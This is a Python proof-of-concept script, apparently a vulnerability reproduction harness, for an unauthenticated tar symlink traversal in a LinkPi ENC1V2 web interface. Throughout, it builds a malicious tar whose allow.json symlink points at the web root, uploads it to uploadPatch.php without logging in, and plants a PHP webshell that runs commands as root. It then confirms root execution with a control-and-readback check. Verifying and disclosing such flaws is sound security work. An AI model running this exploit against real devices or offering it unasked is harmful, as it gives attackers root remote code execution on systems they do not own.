#!/usr/bin/env python3
"""VULN-uploadpatch-tar-symlink-rce - LinkPi ENC1V2 web UI unauthenticated
tar symlink traversal -> root webshell via /link/webflex/link/upd/uploadPatch.php.

/link/webflex/link/upd/uploadPatch.php is a chunked upload handler that includes
no session.php and performs no authentication. After reassembling the upload to
/link/update/update.tar and checking the caller-supplied md5, it extracts two
member names to /tmp with the vendor BusyBox 1.20.2 tar:

    exec("tar xf " . escapeshellarg($finalFile)
         . " link/config/hardware.json allow.json -C /tmp/ 2>/dev/null");

BusyBox tar matches the member `allow.json`. If that member is a *symlink*
(e.g. allow.json -> /link/webflex), every following archive member whose path
starts with `allow.json/` is written through the symlink, outside /tmp and
without any allow-list check. That yields an arbitrary file write as root
(php-fpm runs with -R); writing allow.json/<probe>.php lands in the nginx
web root /link/webflex and executes as root.

The fac / allow.json version checks at the end are bypassed: /tmp/allow.json is
a directory (the symlink), file_get_contents() returns false, json_decode()
returns null, so allow=0 passes the version comparison, and the handler
answers {"success":true,"upload":"0",...}.

Steps (all through the nginx front-end, port 80):
  1. control: GET /dashboard.php      -> 302 /login.php (session gate exists)
  2. control: GET /<probe>.php        -> 404 before the upload
  3. trigger: multipart POST /link/upd/uploadPatch.php with a tar holding
       allow.json              (symlink -> /link/webflex)
       allow.json/<probe>.php  (PHP shell, run marker contains the nonce)
     plus chunkCount=1 chunkIndex=0 chunkSize fileSize fileMd5
  4. readback: GET /<probe>.php?c=id  -> 200 marker + uid=0(root) + REMOTE_ADDR

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import hashlib
import io
import json
import os
import re
import sys
import tarfile
import traceback
import urllib.error
import urllib.request
import uuid


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    """Return (status, headers_dict, body_text). Never raises; no proxy; carries nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


def multipart(fields, files):
    """Build multipart/form-data: fields [(name,value)], files [(name,filename,bytes,ctype)]."""
    boundary = "----vuln" + uuid.uuid4().hex
    out = []
    for name, value in fields:
        out.append(("--" + boundary).encode())
        out.append(('Content-Disposition: form-data; name="%s"' % name).encode())
        out.append(b"")
        out.append(str(value).encode())
    for name, filename, content, ctype in files:
        out.append(("--" + boundary).encode())
        out.append(('Content-Disposition: form-data; name="%s"; filename="%s"' % (name, filename)).encode())
        out.append(("Content-Type: %s" % ctype).encode())
        out.append(b"")
        out.append(content)
    out.append(("--" + boundary + "--").encode())
    out.append(b"")
    return b"\r\n".join(out), "multipart/form-data; boundary=" + boundary


def make_tar(member_name, php_bytes):
    """USTAR tar: allow.json is a symlink to the web root; member name lives under it."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.USTAR_FORMAT) as tf:
        ti = tarfile.TarInfo("allow.json")
        ti.type = tarfile.SYMTYPE
        ti.linkname = "/link/webflex"
        ti.mode = 0o777
        ti.mtime = 0
        tf.addfile(ti)
        ti = tarfile.TarInfo("allow.json/" + member_name)
        ti.size = len(php_bytes)
        ti.mode = 0o644
        ti.mtime = 0
        tf.addfile(ti, io.BytesIO(php_bytes))
    return buf.getvalue()


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    ns = re.sub(r"[^A-Za-z0-9_-]", "", nonce()) or "NOENV"
    rand = uuid.uuid4().hex[:8]
    probe = "up_%s.php" % rand
    marker = "UPPATCH_%s_%s" % (ns, rand)
    php_code = ('<?php echo "%s|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; '
                'system($_GET["c"] ?? "id"); ?>' % marker).encode("utf-8")
    tar_bytes = make_tar(probe, php_code)
    md5 = hashlib.md5(tar_bytes).hexdigest()
    size = len(tar_bytes)

    # 1. control: the normal UI page is gated by link/session.php
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php redirects to login (auth gate exists)",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2. control: probe absent before the upload
    st, hdrs, body = http_request(base + "/" + probe)
    checks.add("control: GET /%s is 404 before trigger" % probe, st == 404, "HTTP %s" % st)

    # 3. trigger: unauthenticated multipart upload of the symlink-traversal tar
    payload, ctype = multipart(
        [("chunkCount", 1), ("chunkIndex", 0), ("chunkSize", size),
         ("fileSize", size), ("fileMd5", md5)],
        [("fileBlob", "update.tar", tar_bytes, "application/octet-stream")],
    )
    st, hdrs, body = http_request(base + "/link/upd/uploadPatch.php", method="POST",
                                  headers={"Content-Type": ctype}, data=payload)
    resp = {}
    try:
        resp = json.loads(body)
    except Exception:
        pass
    ok_trig = st == 200 and resp.get("success") is True and str(resp.get("upload")) == "0"
    checks.add("trigger: POST /link/upd/uploadPatch.php accepted unauthenticated tar",
               ok_trig,
               "HTTP %s success=%r upload=%r body[:160]=%r" % (
                   st, resp.get("success"), resp.get("upload"), body[:160]))

    # 4. readback: the written PHP shell runs as root and echoes the run marker
    st, hdrs, body = http_request(base + "/" + probe + "?c=id")
    m_id = re.search(r"uid=0\(root\)\s+gid=0\(root\)", body)
    m_rem = re.search(r"REMOTE=([0-9A-Fa-f:.]+)", body)
    remote_ip = m_rem.group(1) if m_rem else ""
    checks.add("readback: GET /%s?c=id runs as root and echoes run marker" % probe,
               st == 200 and marker in body and bool(m_id),
               "HTTP %s body=%r" % (st, body.strip()[:160]))
    if m_id and marker in body:
        evidence_parts.append("GET /%s?c=id -> %r" % (probe, body.strip()[:100]))

    # 5. source: the webshell sees a non-loopback client address
    non_loop = bool(remote_ip) and remote_ip not in ("127.0.0.1", "::1", "0.0.0.0")
    checks.add("source: request reaches PHP from a non-loopback client",
               non_loop, "REMOTE_ADDR=%r" % remote_ip)
    if non_loop:
        evidence_parts.append("client %s" % remote_ip)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "unauthenticated tar symlink write to webroot via uploadPatch.php")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
